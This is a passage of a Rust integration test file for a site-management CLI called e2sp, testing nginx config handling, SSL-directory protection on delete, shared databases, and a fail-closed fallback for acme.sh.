        let stderr = e2sp_refused(&["update", life.site.0, "--wp"]);
        let expected = format!("Site '{}' does not exist", life.site.0);
        assert!(stderr.contains(&expected), "{stderr}");
        life.site.assert_fresh();
    }

    /// The first statement of every `#[ignore]`d test in this file.
    const ROOT_LOCK_LINE: &str = "let _root = root_test_lock();";

    /// Whether `line` (trimmed) is a plain `#[ignore]` / `#[ignore = "…"]`
    /// attribute alone on its line: the only ignore form the check accepts.
    fn is_plain_ignore(line: &str) -> bool {
        line == "#[ignore]" || (line.starts_with("#[ignore = \"") && line.ends_with("\"]"))
    }

    /// The function name if `line` (trimmed) is a fn signature, optionally
    /// qualified (`pub`, `pub(crate)`, `async`, `unsafe`, `const`).
    fn fn_signature_name(line: &str) -> Option<&str> {
        let (qualifiers, rest) = line.split_once("fn ")?;
        let qualified = qualifiers.split_whitespace().all(|word| {
            matches!(word, "pub" | "async" | "unsafe" | "const") || word.starts_with("pub(")
        });
        qualified.then(|| rest.split('(').next().unwrap_or(rest))
    }

    /// Problems with the `#[ignore]`d tests in `source` (trimmed lines, rustfmt
    /// layout): a test whose first body line is not [`ROOT_LOCK_LINE`] (by
    /// name); an ignore the check cannot follow (`cfg_attr`, several
    /// attributes on one line), an ignore not followed by a fn, and an
    /// explicit `drop(_root)` (by line). Only attribute and comment lines may
    /// sit between the attribute and its fn.
    fn ignored_tests_without_root_lock(source: &str) -> Vec<String> {
        let lines: Vec<&str> = source.lines().map(str::trim).collect();
        let mut problems = Vec::new();
        for (i, line) in lines.iter().enumerate() {
            if *line == "drop(_root);" {
                problems.push(format!("<drop(_root) at line {}>", i + 1));
            }
            if !(line.starts_with("#[") && line.contains("ignore")) {
                continue;
            }
            if !is_plain_ignore(line) {
                problems.push(format!("<unsupported ignore attribute at line {}>", i + 1));
                continue;
            }
            // The item the attribute applies to: the first non-attribute,
            // non-comment line after it.
            let item = lines[i + 1..]
                .iter()
                .position(|l| !(l.starts_with("#[") || l.starts_with("//")))
                .map(|offset| i + 1 + offset);
            match item.and_then(|at| fn_signature_name(lines[at]).map(|name| (at, name))) {
                Some((at, name)) if lines.get(at + 1) != Some(&ROOT_LOCK_LINE) => {
                    problems.push(name.to_string())
                }
                Some(_) => {}
                None => problems.push(format!("<no fn after line {}>", i + 1)),
            }
        }
        problems
    }

    /// Every root (`#[ignore]`d) test here serializes on the root lock, so
    /// the suite is safe with the default `--test-threads` too.
    #[test]
    fn test_every_ignored_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("integration_tests.rs"));
        assert!(
            missing.is_empty(),
            "start these #[ignore]d tests with `{ROOT_LOCK_LINE}`: {missing:?}"
        );
    }

    /// The same for the root tests in `human_golden.rs`.
    #[test]
    fn test_every_ignored_golden_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("human_golden.rs"));
        assert!(missing.is_empty(), "{missing:?}");
    }

    /// The same for the root tests in `json_contract.rs`.
    #[test]
    fn test_every_ignored_json_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("json_contract.rs"));
        assert!(missing.is_empty(), "{missing:?}");
    }

    /// The same for the root tests in `json_spawn.rs`.
    #[test]
    fn test_every_ignored_json_spawn_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("json_spawn.rs"));
        assert!(missing.is_empty(), "{missing:?}");
    }

    /// The same for the root tests in `json_delete.rs`.
    #[test]
    fn test_every_ignored_json_delete_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("json_delete.rs"));
        assert!(missing.is_empty(), "{missing:?}");
    }

    /// The same for the root tests in `closed_site.rs`.
    #[test]
    fn test_every_ignored_closed_site_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("closed_site.rs"));
        assert!(missing.is_empty(), "no root_test_lock(): {missing:?}");
    }

    /// The same for the root tests in `json_lock.rs`.
    #[test]
    fn test_every_ignored_json_lock_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("json_lock.rs"));
        assert!(missing.is_empty(), "{missing:?}");
    }

    /// The same for the root tests in `json_toggle.rs`.
    #[test]
    fn test_every_ignored_json_toggle_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("json_toggle.rs"));
        assert!(missing.is_empty(), "{missing:?}");
    }

    /// The same for the root tests in `json_update.rs`.
    #[test]
    fn test_every_ignored_json_update_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("json_update.rs"));
        assert!(missing.is_empty(), "{missing:?}");
    }

    /// The same for the root tests in `json_migrate.rs`.
    #[test]
    fn test_every_ignored_json_migrate_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("json_migrate.rs"));
        assert!(missing.is_empty(), "{missing:?}");
    }

    /// The same for the root tests in `migrate_acme.rs`.
    #[test]
    fn test_every_ignored_migrate_acme_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("migrate_acme.rs"));
        assert!(missing.is_empty(), "{missing:?}");
    }

    /// The same for the root tests in `readme_examples.rs`.
    #[test]
    fn test_every_ignored_readme_test_takes_the_root_lock() {
        let missing = ignored_tests_without_root_lock(include_str!("readme_examples.rs"));
        assert!(missing.is_empty(), "{missing:?}");
    }

    /// Runs the check on `lines` joined with newlines. Samples are arrays of
    /// string literals so this file's own scan never sees them as code.
    fn check(lines: &[&str]) -> Vec<String> {
        ignored_tests_without_root_lock(&lines.join("\n"))
    }

    #[test]
    fn test_root_lock_check_accepts_locked_and_unignored_tests() {
        let lock = "    let _root = root_test_lock();";
        assert!(check(&["#[test]", "#[ignore]", "fn a() {", lock, "}"]).is_empty());
        let reason = "#[ignore = \"QA VM\"]";
        assert!(check(&["#[test]", reason, "/// doc", "fn a() {", lock, "}"]).is_empty());
        assert!(check(&["#[test]", "#[ignore]", "pub(crate) async fn a() {", lock]).is_empty());
        assert!(check(&["#[test]", "fn plain() {", "work();", "}"]).is_empty());
        assert!(check(&[]).is_empty());
    }

    #[test]
    fn test_root_lock_check_flags_unlocked_and_late_locks() {
        let lock = "let _root = root_test_lock();";
        assert_eq!(
            check(&["#[ignore]", "fn unlocked() {", "work();", "}"]),
            ["unlocked"]
        );
        assert_eq!(
            check(&["#[ignore]", "fn late() {", "work();", lock, "}"]),
            ["late"]
        );
        assert_eq!(check(&["#[ignore]", "pub fn p() {", "work();"]), ["p"]);
        assert_eq!(check(&["#[ignore]", "async fn q() {", "work();"]), ["q"]);
    }

    #[test]
    fn test_root_lock_check_flags_forms_it_cannot_follow() {
        let lock = "let _root = root_test_lock();";
        // An ignore on a non-fn item is never credited to the next fn.
        assert_eq!(
            check(&["#[ignore]", "struct S;", "fn locked() {", lock, "}"]),
            ["<no fn after line 1>"]
        );
        assert_eq!(check(&["#[ignore]"]), ["<no fn after line 1>"]);
        assert_eq!(
            check(&["#[cfg_attr(unix, ignore)]", "fn a() {", lock]),
            ["<unsupported ignore attribute at line 1>"]
        );
        assert_eq!(
            check(&["#[test] #[ignore]", "fn a() {", lock]),
            ["<unsupported ignore attribute at line 1>"]
        );
        assert_eq!(
            check(&["#[ignore]", "fn a() {", lock, "drop(_root);", "}"]),
            ["<drop(_root) at line 4>"]
        );
    }

    // ===== END P6.8 =====

    // ===== BEGIN P6.9: final-audit fixes (shared dirs, symlinks, legacy, DB owner) =====
    // Root-only `#[ignore]` tests on dedicated `p69-*.e2sp.test` names, same
    // rules as P6.8 (lock first, freshness check, cleanup guards).

    /// Writes a throwaway self-signed `fullchain.pem` + `privkey.pem` into
    /// `dir` (created) with `openssl`, so a test config can load them.
    fn write_test_cert(dir: &str) {
        std::fs::create_dir_all(dir).unwrap();
        let ok = std::process::Command::new("openssl")
            .args(["req", "-x509", "-newkey", "ec", "-pkeyopt"])
            .args(["ec_paramgen_curve:P-256", "-nodes", "-days", "2"])
            .args(["-subj", "/CN=e2sp-test", "-keyout"])
            .arg(format!("{dir}/privkey.pem"))
            .arg("-out")
            .arg(format!("{dir}/fullchain.pem"))
            .output()
            .unwrap()
            .status
            .success();
        assert!(ok, "openssl could not write a test certificate into {dir}");
    }

    /// Whether `nginx -t` accepts the current configuration.
    fn nginx_config_ok() -> bool {
        std::process::Command::new("nginx")
            .arg("-t")
            .output()
            .unwrap()
            .status
            .success()
    }

    /// Reloads nginx, asserting the configuration is valid first.
    fn reload_nginx_checked() {
        assert!(nginx_config_ok(), "nginx -t failed");
        assert!(
            std::process::Command::new("nginx")
                .args(["-s", "reload"])
                .status()
                .unwrap()
                .success()
        );
    }

    /// A hand-written HTTPS server block for `server_name` that loads the
    /// certificate in `ssl_dir` (and serves no files).
    fn https_conf_using(server_name: &str, ssl_dir: &str) -> String {
        format!(
            "server {{\n    listen 443 ssl;\n    server_name {server_name};\n    \
             ssl_certificate {ssl_dir}/fullchain.pem;\n    \
             ssl_certificate_key {ssl_dir}/privkey.pem;\n    return 204;\n}}\n"
        )
    }

    /// Drops a test-made database on drop (also after a panic). Best effort.
    struct DropDbOnDrop(String);

    impl Drop for DropDbOnDrop {
        /// `DROP DATABASE IF EXISTS`, reported on failure.
        fn drop(&mut self) {
            if !sql_exec(&format!("DROP DATABASE IF EXISTS `{}`", self.0)) {
                eprintln!("cleanup failed: drop database {} manually", self.0);
            }
        }
    }

    /// Asserts `delete <site>` (and with `--force`) refused because `config`
    /// uses `dir`, and that `nginx -t` still passes.
    fn assert_delete_refused_dir_in_use(site: &str, dir: &str, config: &str) {
        for args in [&["delete", site][..], &["delete", site, "--force"]] {
            let stderr = e2sp_refused(args);
            assert!(
                stderr.contains(&format!("Cannot delete site '{site}'")),
                "{args:?}: {stderr}"
            );
            assert!(
                stderr.contains(&format!("{dir} is used by {config}")),
                "{args:?}: {stderr}"
            );
            assert!(stderr.contains("nothing was changed"), "{stderr}");
            assert!(nginx_config_ok(), "{args:?} broke nginx");
        }
    }

    /// F1 (managed): another config loads certificates from a managed
    /// site's SSL dir. `delete` (± `--force`) refuses before any change
    /// (config, site dir, SSL dir, served site and `nginx -t` intact); once
    /// that config is gone, `delete` removes everything.
    #[test]
    #[ignore]
    fn test_p69_delete_keeps_ssl_dir_used_by_another_config_as_root() {
        let _root = root_test_lock();
        let other = SslTestSite("p69-other.e2sp.test");
        other.assert_fresh();
        let mut life = LifecycleCleanup::fresh("p69-ms.e2sp.test");
        life.spawn(&["--no-wp"]);
        let ssl_dir = life.site.ssl_root();
        write_test_cert(&ssl_dir);
        std::fs::write(other.conf(), https_conf_using(other.0, &ssl_dir)).unwrap();
        let other_guard = RemoveOnDrop(other.conf());
        reload_nginx_checked();
        let (conf, root_tree, ssl_tree) = (
            file_bytes(&life.site.conf()),
            tree_listing(&life.site.root()),
            tree_listing(&ssl_dir),
        );

        assert_delete_refused_dir_in_use(life.site.0, &ssl_dir, &other.conf());
        assert_eq!(file_bytes(&life.site.conf()), conf);
        assert_eq!(tree_listing(&life.site.root()), root_tree);
        assert_eq!(tree_listing(&ssl_dir), ssl_tree);
        assert_serves_static_index(life.site.0);

        drop(other_guard);
        reload_nginx_checked();
        life.delete();
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    /// F1 (`--force`, no e2sp config): a hand-written `<site>-custom.conf`
    /// loads certificates from the e2sp-named SSL dir. `delete` lists the
    /// leftover, `delete --force` refuses (dir in use), both change nothing
    /// and keep `nginx -t` passing; without that config `--force` removes it.
    #[test]
    #[ignore]
    fn test_p69_delete_force_keeps_ssl_dir_used_by_custom_config_as_root() {
        let _root = root_test_lock();
        let site = SslTestSite("p69-hw.e2sp.test");
        site.assert_fresh();
        let custom = "/etc/nginx/conf.d/p69-hw.e2sp.test-custom.conf";
        assert!(
            std::fs::symlink_metadata(custom).is_err(),
            "{custom} exists"
        );
        let ssl_dir = site.ssl_root();
        let ssl_guard = RemoveOnDrop(ssl_dir.clone());
        write_test_cert(&ssl_dir);
        std::fs::write(custom, https_conf_using(site.0, &ssl_dir)).unwrap();
        let custom_guard = RemoveOnDrop(custom.to_string());
        reload_nginx_checked();
        let ssl_tree = tree_listing(&ssl_dir);

        let stderr = e2sp_refused(&["delete", site.0]);
        assert!(stderr.contains("leftovers were found"), "{stderr}");
        let stderr = e2sp_refused(&["delete", site.0, "--force"]);
        assert!(
            stderr.contains(&format!("{ssl_dir} is used by {custom}")),
            "{stderr}"
        );
        assert_eq!(tree_listing(&ssl_dir), ssl_tree);
        assert!(nginx_config_ok(), "the refused delete broke nginx");

        drop(custom_guard);
        reload_nginx_checked();
        e2sp_ok(&["delete", site.0, "--force"]);
        assert!(std::fs::symlink_metadata(&ssl_dir).is_err());
        assert!(e2sp_ok(&["delete", site.0]).contains("nothing to delete"));
        drop(ssl_guard);
    }

    /// F2: a dangling symlink at the site root is a leftover `delete`
    /// lists; `delete --force` removes the link (never its target) and a
    /// further `delete` finds nothing (no refuse/force loop).
    #[test]
    #[ignore]
    fn test_p69_delete_force_removes_dangling_root_symlink_as_root() {
        let _root = root_test_lock();
        let site = SslTestSite("p69-dang.e2sp.test");
        site.assert_fresh();
        let target = "/nonexistent-p69-dang.e2sp.test";
        assert!(
            std::fs::symlink_metadata(target).is_err(),
            "{target} exists"
        );
        std::os::unix::fs::symlink(target, site.root()).unwrap();
        let _link_guard = RemoveOnDrop(site.root());

        let stderr = e2sp_refused(&["delete", site.0]);
        assert!(stderr.contains("site directory"), "{stderr}");
        e2sp_ok(&["delete", site.0, "--force"]);
        assert!(std::fs::symlink_metadata(site.root()).is_err(), "link kept");
        assert!(e2sp_ok(&["delete", site.0]).contains("nothing to delete"));
    }

    /// F4: `p69-col-a` (static) and `p69.col.a` (WordPress: its DB plus a
    /// test-made `wp-config.php`) share `wp_p69_col_a_e2sp_test`. Deleting
    /// the static site keeps the DB ("used by" the WP site); deleting the
    /// WP site drops it although a static site maps to the same name.
    #[test]
    #[ignore]
    fn test_p69_static_site_never_owns_a_shared_db_as_root() {
        let _root = root_test_lock();
        let mut fixed = LifecycleCleanup::fresh("p69-col-a.e2sp.test");
        let mut wp = LifecycleCleanup::fresh("p69.col.a.e2sp.test");
        let db = wp.site.db_name();
        assert_eq!(db, fixed.site.db_name());
        fixed.spawn(&["--no-wp"]);
        wp.spawn(&["--no-wp"]);
        let _db_guard = DropDbOnDrop(db.clone());
        assert!(sql_exec(&format!(
            "CREATE DATABASE `{db}`; CREATE TABLE `{db}`.`wp_options` (id INT)"
        )));
        std::fs::write(format!("{}/wp-config.php", wp.site.root()), "<?php\n").unwrap();

        let out = e2sp_ok(&["delete", fixed.site.0]);
        fixed.delete_site = false;
        assert!(
            out.contains(&format!("is used by site '{}'; not dropped", wp.site.0)),
            "{out}"
        );
        assert!(
            database_exists(&db),
            "the static site's delete dropped the DB"
        );

        fixed.spawn(&["--no-wp"]);
        let out = e2sp_ok(&["delete", wp.site.0]);
        wp.delete_site = false;
        assert!(!out.contains("not dropped"), "{out}");
        assert!(
            !database_exists(&db),
            "the WP site's DB was kept for a static site"
        );
        fixed.delete();
    }

    /// F5: a managed `<site>.conf.deactivated` whose site dir is gone still
    /// blocks `spawn` (WP or static): exit 1 suggesting `activate` /
    /// `delete`, no `.conf` or site dir created; `delete` then cleans up.
    #[test]
    #[ignore]
    fn test_p69_spawn_refuses_existing_deactivated_config_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("p69-dz.e2sp.test");
        life.spawn(&["--no-wp"]);
        e2sp_ok(&["deactivate", life.site.0]);
        std::fs::remove_dir_all(life.site.root()).unwrap(); // test-made
        let deactivated = file_bytes(&life.deactivated_conf());

        for args in [
            &["spawn", life.site.0, "--no-wp"][..],
            &["spawn", life.site.0],
        ] {
            let stderr = e2sp_refused(args);
            assert!(
                stderr.contains("already exists as a deactivated site"),
                "{args:?}: {stderr}"
            );
            assert!(stderr.contains("e2sp activate"), "{stderr}");
            assert!(
                std::fs::symlink_metadata(life.site.conf()).is_err(),
                "{args:?}"
            );
            assert!(
                std::fs::symlink_metadata(life.site.root()).is_err(),
                "{args:?}"
            );
            assert_eq!(file_bytes(&life.deactivated_conf()), deactivated);
        }
        life.delete();
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    /// I1: the SSL dir is used outside `conf.d` or not by its absolute path:
    /// from `sites-enabled` (Debian's default include), through an
    /// `include`d snippet, as `ssl/<site>/…` (relative to `/etc/nginx`) and
    /// as `./ssl/<site>`, `/etc/nginx//ssl/<site>`, `/etc/nginx/./ssl/<site>`.
    /// Each time `delete` (± `--force`) refuses before any change, naming
    /// the file `nginx -T` reports, and `nginx -t` keeps passing.
    #[test]
    #[ignore]
    fn test_p69_delete_sees_every_config_nginx_loads_as_root() {
        let _root = root_test_lock();
        let other = SslTestSite("p69-loaded.e2sp.test");
        other.assert_fresh();
        let site = "p69-ld.e2sp.test";
        let ssl_dir = SslTestSite(site).ssl_root();
        let sites_enabled = "/etc/nginx/sites-enabled";
        let enabled = format!("{sites_enabled}/{}", other.0);
        let snippet = format!("/etc/nginx/{}.inc", other.0);
        for path in [&enabled, &snippet] {
            assert!(std::fs::symlink_metadata(path).is_err(), "{path} exists");
        }
        let block = |certs: &str| {
            format!(
                "server {{\n    listen 443 ssl;\n    server_name {};\n    {certs}\n    return 204;\n}}\n",
                other.0
            )
        };
        let absolute = format!(
            "ssl_certificate {ssl_dir}/fullchain.pem; ssl_certificate_key {ssl_dir}/privkey.pem;"
        );
        let relative = format!(
            "ssl_certificate ssl/{site}/fullchain.pem; ssl_certificate_key ssl/{site}/privkey.pem;"
        );
        // (files to write, the file delete must name)
        let mut variants = vec![
            (
                vec![
                    (other.conf(), block(&format!("include {snippet};"))),
                    (snippet.clone(), absolute.clone()),
                ],
                snippet.clone(),
            ),
            (vec![(other.conf(), block(&relative))], other.conf()),
        ];
        // Other spellings nginx resolves to the same files.
        for dir in [
            format!("./ssl/{site}"),
            format!("/etc/nginx//ssl/{site}"),
            format!("/etc/nginx/./ssl/{site}"),
        ] {
            let certs = format!(
                "ssl_certificate {dir}/fullchain.pem; ssl_certificate_key {dir}/privkey.pem;"
            );
            variants.push((vec![(other.conf(), block(&certs))], other.conf()));
        }
        if std::path::Path::new(sites_enabled).is_dir() {
            variants.push((vec![(enabled.clone(), block(&absolute))], enabled.clone()));
        } else {
            // The image is Debian's nginx: sites-enabled must exist there.
            assert!(!in_e2e_image(), "{sites_enabled} is missing in the image");
            print_skip(
                "test_p69_delete_sees_every_config_nginx_loads_as_root (sites-enabled case)",
                "/etc/nginx/sites-enabled is missing",
            );
        }

        for (files, user) in variants {
            let mut life = LifecycleCleanup::fresh(site);
            life.spawn(&["--no-wp"]);
            write_test_cert(&ssl_dir);
            let guards: Vec<RemoveOnDrop> = files
                .iter()
                .map(|(path, content)| {
                    std::fs::write(path, content).unwrap();
                    RemoveOnDrop(path.clone())
                })
                .collect();
            reload_nginx_checked();
            let ssl_tree = tree_listing(&ssl_dir);

            assert_delete_refused_dir_in_use(site, &ssl_dir, &user);
            assert!(std::path::Path::new(&life.site.conf()).exists(), "{user}");
            assert_eq!(tree_listing(&ssl_dir), ssl_tree, "{user}");
            assert_serves_static_index(site);

            drop(guards);
            reload_nginx_checked();
            life.delete();
            assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
        }
    }

    /// M1: a deactivated site is not "missing" just because a legacy
    /// letter-case variant exists: `deactivate` again is a no-op (exit 0,
    /// "Nothing to deactivate"), no case hint.
    #[test]
    #[ignore]
    fn test_p69_case_hint_only_without_own_config_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("p69-cv.e2sp.test");
        let legacy = life.site.conf().replace("p69-cv", "P69-Cv");
        assert!(
            std::fs::symlink_metadata(&legacy).is_err(),
            "{legacy} exists"
        );
        life.spawn(&["--no-wp"]);
        e2sp_ok(&["deactivate", life.site.0]);
        std::fs::write(&legacy, format!("# {HTTP_CONFIG_MARKER}\n")).unwrap();
        let _legacy_guard = RemoveOnDrop(legacy);

        let out = e2sp_ok(&["deactivate", life.site.0]);
        assert!(out.contains("Nothing to deactivate"), "{out}");
        assert!(std::path::Path::new(&life.deactivated_conf()).exists());
    }

    // ===== END P6.9 =====

    // ===== BEGIN acme.sh outside PATH (follow-up): fallback + fail closed =====
    // e2sp runs acme.sh from root's PATH, else /root/.acme.sh/acme.sh (the
    // official installer's location) if trusted. These tests hide the image's
    // /usr/local/bin/acme.sh by running e2sp with a PATH without it, and
    // install a copy of the fake as that fallback (container-global state:
    // e2e image only, removed on drop).

    /// acme.sh's official install location for root (e2sp's fallback).
    const ACME_FALLBACK: &str = "/root/.acme.sh/acme.sh";

    /// Where the e2e image installs the fake acme.sh (on PATH).
    const FAKE_ACME_ON_PATH: &str = "/usr/local/bin/acme.sh";

    /// Directory holding the `sudo`/`systemctl` shims of the e2e image (the
    /// fake's reloadcmd needs them) but no acme.sh, followed by the system
    /// dirs: a PATH on which acme.sh is not found. Panics if one is.
    struct PathWithoutAcme {
        dir: tempfile::TempDir,
    }

    impl PathWithoutAcme {
        /// Builds the shim dir (symlinks to the image's shims).
        fn new() -> Self {
            let dir = tempfile::TempDir::new().unwrap();
            for shim in ["sudo", "systemctl"] {
                std::os::unix::fs::symlink(format!("/usr/local/bin/{shim}"), dir.path().join(shim))
                    .unwrap();
            }
            let this = Self { dir };
            for entry in std::env::split_paths(&this.value()) {
                assert!(!entry.join("acme.sh").exists(), "acme.sh in {entry:?}");
            }
            this
        }

        /// The PATH value.
        fn value(&self) -> String {
            format!(
                "{}:/usr/sbin:/usr/bin:/sbin:/bin",
                self.dir.path().display()
            )
        }

        /// Runs `e2sp <args>` with this PATH; returns (exit code, stdout + stderr).
        fn e2sp(&self, args: &[&str]) -> (Option<i32>, String) {
            let out = cmd!()
                .args(args)
                .env("PATH", self.value())
                .output()
                .unwrap();
            let text = format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            (out.status.code(), text)
        }
    }

    /// The fake installed at [`ACME_FALLBACK`] with `mode`; removes the file
    /// (and `/root/.acme.sh` if it created it and it is empty) on drop.
    struct FallbackAcme {
        created_home: bool,
    }

    impl FallbackAcme {
        /// Installs it; panics if [`ACME_FALLBACK`] already exists (never
        /// adopts foreign state).
        fn install(mode: u32) -> Self {
            let path = std::path::Path::new(ACME_FALLBACK);
            assert!(
                std::fs::symlink_metadata(path).is_err(),
                "{ACME_FALLBACK} exists"
            );
            let home = path.parent().unwrap();
            let created_home = !home.exists();
            std::fs::create_dir_all(home).unwrap();
            let guard = Self { created_home };
            write_executable(path, &std::fs::read(FAKE_ACME_ON_PATH).unwrap(), mode);
            guard
        }
    }

    impl Drop for FallbackAcme {
        /// Removes the installed copy (and the home dir it created, if empty).
        fn drop(&mut self) {
            if let Err(e) = std::fs::remove_file(ACME_FALLBACK) {
                eprintln!("cleanup failed: remove {ACME_FALLBACK} manually: {e}");
            }
            if self.created_home {
                // Non-recursive: keeps any acme.sh state written meanwhile.
                let _ = std::fs::remove_dir(std::path::Path::new(ACME_FALLBACK).parent().unwrap());
            }
        }
    }

    /// Gates shared by the tests below: fake acme.sh on PATH, e2e image.
    fn acme_fallback_gates(test: &str) -> bool {
        fake_acme_or_skip(test) && e2e_image_or_skip(test, &format!("installs {ACME_FALLBACK}"))
    }

    /// acme.sh only at /root/.acme.sh/acme.sh (not on PATH): `spawn --ssl`
    /// issues and installs through it, and `delete` unregisters the domain
    /// instead of treating it as not registered.
    #[test]
    #[ignore]
    fn test_acme_fallback_outside_path_spawn_and_delete_as_root() {
        let _root = root_test_lock();
        if !acme_fallback_gates("test_acme_fallback_outside_path_spawn_and_delete_as_root") {
            return;
        }
        let site = SslTestSite("acme-fallback.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        let _fallback = FallbackAcme::install(0o755);
        let path = PathWithoutAcme::new();

        let (code, out) = path.e2sp(&["spawn", site.0, "--ssl", "--no-wp"]);
        cleanup.delete_site = code == Some(0);
        assert_eq!(code, Some(0), "{out}");
        assert_ssl_installed(&site);

        let (code, out) = path.e2sp(&["delete", site.0]);
        assert_eq!(code, Some(0), "{out}");
        cleanup.delete_site = false;
        assert_eq!(site.site_leftovers(), Vec::<String>::new());
        assert!(!std::path::Path::new(&site.acme_conf()).exists(), "{out}");
        assert!(std::path::Path::new(&format!("{}.removed", site.acme_conf())).is_file());
    }

    /// `delete` never reports a registered domain as not registered: with an
    /// untrusted (world-writable) fallback, and then with no acme.sh at all
    /// while its domain conf exists, it refuses before removing anything
    /// (`--force` included, with or without a config). Without a
    /// registration, an untrusted fallback only warns.
    #[test]
    #[ignore]
    fn test_delete_fails_closed_without_usable_acme_as_root() {
        let _root = root_test_lock();
        if !acme_fallback_gates("test_delete_fails_closed_without_usable_acme_as_root") {
            return;
        }
        let site = SslTestSite("acme-closed.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        let spawned = cmd!()
            .args(["spawn", site.0, "--ssl", "--no-wp"])
            .output()
            .unwrap();
        cleanup.delete_site = spawned.status.success();
        assert!(
            spawned.status.success(),
            "{}",
            String::from_utf8_lossy(&spawned.stderr)
        );
        let intact = vec![site.conf(), site.root(), site.ssl_root()];
        assert_eq!(site.site_leftovers(), intact);
        let path = PathWithoutAcme::new();
        let refused_up_front = |out: &str| {
            assert!(
                out.contains(&format!("✗ Cannot delete site '{}'", site.0)),
                "{out}"
            );
            assert!(out.contains("Nothing was changed"), "{out}");
            assert!(out.contains(&site.acme_conf()), "{out}");
            assert!(!out.contains("Attempting to"), "{out}");
            assert!(std::path::Path::new(&site.acme_conf()).is_file(), "{out}");
        };

        // An attacker-writable fallback is never run: refused, nothing removed.
        let insecure = FallbackAcme::install(0o777);
        let (code, out) = path.e2sp(&["delete", site.0]);
        assert_eq!(code, Some(1), "{out}");
        let refusal = format!(
            "refusing to run acme.sh at {ACME_FALLBACK}: {ACME_FALLBACK} must not be group/world-writable"
        );
        assert!(out.contains(&refusal), "{out}");
        refused_up_front(&out);
        assert_eq!(site.site_leftovers(), intact, "{out}");
        drop(insecure);

        // No acme.sh at all: the same, and --force does not bypass it.
        for args in [&["delete", site.0][..], &["delete", site.0, "--force"]] {
            let (code, out) = path.e2sp(args);
            assert_eq!(code, Some(1), "{out}");
            assert!(out.contains("acme.sh was not found"), "{out}");
            refused_up_front(&out);
            assert_eq!(site.site_leftovers(), intact, "{out}");
        }

        // Without a config (leftovers), --force is refused up front too.
        std::fs::remove_file(site.conf()).unwrap();
        let (code, out) = path.e2sp(&["delete", site.0, "--force"]);
        assert_eq!(code, Some(1), "{out}");
        refused_up_front(&out);
        assert!(!out.contains("removing its leftovers"), "{out}");
        assert_eq!(site.site_leftovers(), intact[1..], "{out}");

        // acme.sh on PATH unregisters it; then nothing is left to fail on.
        let forced = cmd!().args(["delete", site.0, "--force"]).output().unwrap();
        assert!(
            forced.status.success(),
            "{}",
            String::from_utf8_lossy(&forced.stderr)
        );
        cleanup.delete_site = false;
        assert_eq!(site.site_leftovers(), Vec::<String>::new());
        assert!(!std::path::Path::new(&site.acme_conf()).exists());
        let _insecure = FallbackAcme::install(0o777);
        let (code, out) = path.e2sp(&["delete", site.0]);
        assert_eq!(code, Some(0), "{out}");
        assert!(out.contains("does not exist; nothing to delete"), "{out}");
        assert!(out.contains(&refusal), "{out}");
        assert!(out.contains("treating it as not registered"), "{out}");
    }

    // ===== END acme.sh outside PATH =====

    // ===== BEGIN Pebble: the real acme.sh against a local ACME server =====
    // Root-only `#[ignore]` tests for what the fake acme.sh cannot prove; they
    // run in the e2e image built with ACME=pebble (docker/README.md) and are
    // skipped anywhere else. Domains `pebble-*.e2sp.test`. Every name resolves
    // to 127.0.0.1 for the CA's validation, unless a test breaks its DNS.
    // List every new test in docker/common/pebble/tests.txt.

    /// The CA certificate behind the certificates of this container's Pebble.
    const PEBBLE_ROOT: &str = "/run/e2sp-e2e/acme/root.pem";

    /// Access log of the proxy in front of Pebble (`<port> <method> <uri>
    /// <status>` per request of acme.sh).
    const PEBBLE_REQUESTS: &str = "/var/log/e2sp-e2e/acme-proxy.log";

    /// A domain whose DNS the CA cannot resolve; works again on drop.
    struct BrokenDns(&'static str);

    impl BrokenDns {
        /// Makes every DNS answer for `domain` a SERVFAIL.
        fn new(domain: &'static str) -> Self {
            assert!(Self::control("set-servfail", domain), "set-servfail");
            Self(domain)
        }

        /// Sends `command` for `domain` to the test DNS server.
        fn control(command: &str, domain: &str) -> bool {
            std::process::Command::new("curl")
                .args(["-fsS", "--max-time", "5", "-d"])
                .arg(format!("{{\"host\":\"{domain}\"}}"))
                .arg(format!("http://127.0.0.1:8055/{command}"))
                .status()
                .is_ok_and(|s| s.success())
        }
    }

    impl Drop for BrokenDns {
        /// Restores the default answer (127.0.0.1).
        fn drop(&mut self) {
            if !Self::control("clear-servfail", self.0) {
                eprintln!("cleanup failed: DNS of {} stays broken", self.0);
            }
        }
    }

    /// Runs `e2sp <args>` with extra environment `env`; arms `cleanup` after a
    /// successful spawn. Returns (exit code, stdout + stderr).
    fn pebble_e2sp(
        cleanup: &mut SslCleanup,
        args: &[&str],
        env: &[(&str, &str)],
    ) -> (Option<i32>, String) {
        let out = cmd!()
            .args(args)
            .envs(env.iter().copied())
            .output()
            .unwrap();
        if args.first() == Some(&"spawn") {
            cleanup.delete_site |= out.status.success();
        }
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        (out.status.code(), text)
    }

    /// [`pebble_e2sp`] with a healthy CA, asserting success; returns the output.
    fn pebble_ok(cleanup: &mut SslCleanup, args: &[&str]) -> String {
